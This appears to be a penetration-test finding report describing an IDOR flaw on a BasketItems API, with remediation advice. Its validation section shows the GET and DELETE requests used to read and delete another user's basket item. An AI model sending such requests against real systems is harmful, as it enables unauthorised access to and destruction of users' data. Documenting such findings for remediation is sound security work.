# Insecure Direct Object Reference (IDOR)

## Description

Testing identified direct access to BasketItems resources through predictable object identifiers.

Example endpoint:

```http
GET /api/BasketItems/4
```

The application returned object data when the identifier was modified.

---

## Validation

### Enumeration

The object ID was modified and the application returned valid data.

Example:

```http
GET /api/BasketItems/4
```

Response:

```json
{
  "ProductId": 4,
  "BasketId": 2,
  "id": 4
}
```

### Deletion

A DELETE request was issued directly against the resource.

```http
DELETE /api/BasketItems/4
```

Response:

```http
HTTP/1.1 200 OK
```

The resource was successfully removed.

---

## Impact

An attacker could:

- Access unauthorized resources
- Modify resources
- Delete resources belonging to other users

---

## Recommendation

- Implement object-level authorization checks.
- Validate ownership before allowing access.
- Enforce access control on all resource operations.

---

## Evidence

See:

- 07-idor-enumeration.png
- 08-idor-delete.png